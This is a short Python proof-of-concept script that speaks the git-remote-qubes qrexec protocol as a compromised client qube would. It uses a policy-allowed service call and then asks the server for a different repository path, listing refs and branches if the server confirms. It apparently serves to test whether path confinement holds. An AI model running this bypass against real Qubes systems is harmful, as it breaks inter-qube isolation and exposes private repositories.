"""Talk the git-remote-qubes protocol directly, the way a compromised client qube can.
usage: git_attack.py TARGET_QUBE QREXEC_ARG|- REPO_PATH
Calls ruddo.Git+QREXEC_ARG (allowed by dom0 policy) but asks the server for REPO_PATH on
stdin, then prints the refs that git upload-pack on the server advertises."""
import shlex
import subprocess
import sys

target, arg, path = sys.argv[1:4]
svc = "ruddo.Git" + ("" if arg == "-" else "+" + arg)
p = subprocess.Popen(["/usr/lib/qubes/qrexec-client-vm", target, svc],
                     stdin=subprocess.PIPE, stdout=subprocess.PIPE, bufsize=0)
q = " ".join(shlex.quote(x) for x in ["origin", path])
p.stdin.write(f"{len(q)}\n{q}".encode())
line = p.stdout.readline()
print(f"service={svc} requested_path={path} server_said={line!r}")
if line != b"confirmed\n":
    print("RESULT refused")
    sys.exit(1)
p.stdin.write(b"connect git-upload-pack\n")
p.stdout.readline()
refs = []
while True:
    hdr = p.stdout.read(4)
    if not hdr or hdr == b"0000":
        break
    data = p.stdout.read(int(hdr, 16) - 4)
    refs.append(data.split(b"\0")[0].decode().strip())
p.stdin.write(b"0000")
p.stdin.close()
p.wait()
for r in refs:
    print("REF", r)
branches = sorted(r.split()[1] for r in refs if " refs/heads/" in r)
print("RESULT branches=" + ",".join(branches))
